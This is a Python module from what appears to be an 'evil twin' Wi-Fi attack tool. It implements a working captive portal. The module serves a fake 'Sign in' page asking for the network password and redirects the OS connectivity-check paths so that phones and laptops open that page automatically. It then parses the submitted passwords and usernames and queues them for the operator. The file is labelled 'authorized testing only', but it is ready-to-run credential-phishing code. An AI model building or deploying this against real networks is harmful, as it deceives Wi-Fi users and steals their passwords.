"""Minimal, air-gapped captive portal for credential capture.

Authorized testing only. The portal uses only the Python standard library and
serves an embedded HTML page with no CDN or other network assets.
"""

from __future__ import annotations

import html
import logging
import queue
import threading
from collections.abc import Callable
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any
from urllib.parse import parse_qs

from ..config.models import EvilTwinConfig
from ..errors import EvilTwinError
from .models import Credential

_MAX_POST_BYTES = 8192

_PASSWORD_FIELDS = ("password", "passphrase", "pwd", "key", "wpa")
_USERNAME_FIELDS = ("username", "identity", "user", "email")


def render_portal_page(server_name: str) -> str:
    """Return the self-contained credential form."""

    title = html.escape(server_name or "Wi-Fi")
    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{title}</title>
<style>
  :root {{ color-scheme: dark; }}
  * {{ box-sizing: border-box; }}
  body {{ margin: 0; min-height: 100vh; display: grid; place-items: center;
         font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
         background: radial-gradient(circle at top, #1f2937, #0b1120 70%);
         color: #e5e7eb; }}
  main {{ width: min(92vw, 420px); padding: 2.2rem; border-radius: 18px;
          background: rgba(17, 24, 39, 0.92); border: 1px solid #374151;
          box-shadow: 0 24px 60px rgba(0, 0, 0, 0.45); }}
  h1 {{ margin: 0 0 .4rem; font-size: 1.45rem; }}
  p {{ margin: 0 0 1.4rem; color: #9ca3af; font-size: .95rem; }}
  label {{ display: block; margin: 1rem 0 .45rem; font-size: .85rem;
           color: #d1d5db; }}
  input {{ width: 100%; padding: .8rem .9rem; border-radius: 10px;
           border: 1px solid #4b5563; background: #111827; color: #f9fafb;
           font-size: 1rem; }}
  input:focus {{ outline: 2px solid #38bdf8; border-color: transparent; }}
  button {{ width: 100%; margin-top: 1.4rem; padding: .85rem;
            border: 0; border-radius: 10px; background: #0ea5e9;
            color: #001018; font-size: 1rem; font-weight: 700;
            cursor: pointer; }}
  button:hover {{ background: #38bdf8; }}
  small {{ display: block; margin-top: 1.2rem; color: #6b7280;
           font-size: .75rem; line-height: 1.4; }}
</style>
</head>
<body>
<main>
  <h1>Sign in to {title}</h1>
  <p>Enter the network password to restore internet access.</p>
  <form method="post" action="/">
    <label for="username">Username (if required)</label>
    <input id="username" name="username" type="text" autocomplete="off"
           autocapitalize="off" spellcheck="false">
    <label for="password">Password</label>
    <input id="password" name="password" type="password" autocomplete="off"
           autocapitalize="off" spellcheck="false" required>
    <button type="submit">Connect</button>
  </form>
  <small>Authorized security testing only. Credentials are handled by the
  engagement operator.</small>
</main>
</body>
</html>
"""


class PortalHTTPServer(ThreadingHTTPServer):
    """HTTP server carrying the credential queue and display metadata."""

    daemon_threads = True
    allow_reuse_address = True

    def __init__(
        self,
        address: tuple[str, int],
        *,
        server_name: str,
        credentials: queue.Queue[Credential],
        logger: logging.Logger,
        on_first_hit: Callable[[], None] | None = None,
    ) -> None:
        self.portal_name = server_name
        self.credentials = credentials
        self.logger = logger
        self.on_first_hit = on_first_hit
        self._hit_lock = threading.Lock()
        self._hit_seen = False
        super().__init__(address, PortalRequestHandler)

    def note_hit(self) -> None:
        """Notify the orchestrator on the first HTTP request from a client."""

        callback: Callable[[], None] | None = None
        with self._hit_lock:
            if self._hit_seen:
                return
            self._hit_seen = True
            callback = self.on_first_hit
        if callback is not None:
            try:
                callback()
            except Exception:  # pragma: no cover - UI callback boundary
                self.logger.debug("portal first-hit callback failed", exc_info=True)


class PortalRequestHandler(BaseHTTPRequestHandler):
    """Serve the form and capture POSTed credentials."""

    server: PortalHTTPServer

    def log_message(self, format: str, *args: Any) -> None:
        self.server.logger.debug("portal: " + format, *args)

    def _send_bytes(
        self,
        payload: bytes,
        status: HTTPStatus,
        *,
        content_type: str,
        location: str | None = None,
    ) -> None:
        self.send_response(status)
        if location is not None:
            self.send_header("Location", location)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(payload)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if payload:
            self.wfile.write(payload)

    def _send_html(self, body: str, status: HTTPStatus = HTTPStatus.OK) -> None:
        self._send_bytes(
            body.encode("utf-8"),
            status,
            content_type="text/html; charset=utf-8",
        )

    def _send_redirect(self, location: str) -> None:
        self._send_bytes(
            b"",
            HTTPStatus.FOUND,
            content_type="text/plain; charset=utf-8",
            location=location,
        )

    def do_HEAD(self) -> None:
        self.server.note_hit()
        self._send_html(render_portal_page(self.server.portal_name))

    def do_GET(self) -> None:
        self.server.note_hit()
        path = self.path.split("?", 1)[0]
        # Captive-portal probes must return something the OS treats as "not the
        # real internet" so it opens the sign-in page. Android/iOS/macOS/Windows
        # each use a different probe path.
        if path in {
            "/generate_204",
            "/gen_204",
            "/ncsi.txt",
            "/connecttest.txt",
            "/redirect",
        }:
            self._send_redirect("/")
            return
        self._send_html(render_portal_page(self.server.portal_name))

    def do_POST(self) -> None:
        self.server.note_hit()
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0 or length > _MAX_POST_BYTES:
            self._send_html(
                render_portal_page(self.server.portal_name),
                HTTPStatus.BAD_REQUEST,
            )
            return

        raw = self.rfile.read(length).decode("utf-8", errors="replace")
        fields = parse_qs(raw, keep_blank_values=True)
        password = next(
            (fields[name][0] for name in _PASSWORD_FIELDS if fields.get(name)),
            "",
        )
        username = next(
            (fields[name][0] for name in _USERNAME_FIELDS if fields.get(name)),
            "",
        )
        client = self.client_address[0] if self.client_address else ""
        if password:
            credential = Credential(
                password=password,
                username=username,
                client=client,
            )
            self.server.credentials.put(credential)
            # Never log the secret at INFO; the orchestrator decides whether
            # DEBUG capture is allowed.
            self.server.logger.info("portal credential received from %s", client)
        self._send_html(
            "<!doctype html><html><body style='font-family:sans-serif'>"
            "<h1>Connected</h1><p>You can close this window.</p>"
            "</body></html>"
        )


class PortalServer:
    """Own the portal HTTP server and its credential queue."""

    def __init__(
        self,
        config: EvilTwinConfig,
        *,
        host: str | None = None,
        port: int | None = None,
        logger: logging.Logger | None = None,
        on_first_hit: Callable[[], None] | None = None,
    ) -> None:
        self.config = config
        self.host = host or config.portal.ip
        self.port = config.portal.port if port is None else port
        self.logger = logger or logging.getLogger(__name__)
        self.on_first_hit = on_first_hit
        self.credentials: queue.Queue[Credential] = queue.Queue()
        self._server: PortalHTTPServer | None = None
        self._thread: threading.Thread | None = None

    @property
    def bound_port(self) -> int:
        if self._server is None:
            return self.port
        address = self._server.server_address
        return int(address[1])

    def start(self) -> None:
        if self._server is not None:
            return
        try:
            self._server = PortalHTTPServer(
                (self.host, self.port),
                server_name=self.config.portal.server_name,
                credentials=self.credentials,
                logger=self.logger,
                on_first_hit=self.on_first_hit,
            )
        except OSError as exc:
            raise EvilTwinError(
                f"could not bind the captive portal on {self.host}:{self.port}: {exc}"
            ) from exc
        self._thread = threading.Thread(
            target=self._server.serve_forever,
            name="evil-twin-portal",
            daemon=True,
        )
        self._thread.start()
        self.logger.info("captive portal listening on %s:%s", self.host, self.bound_port)

    def wait_for_credential(self, timeout: float) -> Credential | None:
        try:
            return self.credentials.get(timeout=max(0.0, timeout))
        except queue.Empty:
            return None

    def stop(self) -> None:
        server = self._server
        if server is None:
            return
        server.shutdown()
        server.server_close()
        thread = self._thread
        if thread is not None and thread.is_alive():
            thread.join(timeout=2.0)
        self._server = None
        self._thread = None
        self.logger.info("captive portal stopped")

    def __enter__(self) -> PortalServer:
        self.start()
        return self

    def __exit__(
        self,
        exc_type: type[BaseException] | None,
        exc: BaseException | None,
        tb: object,
    ) -> None:
        self.stop()
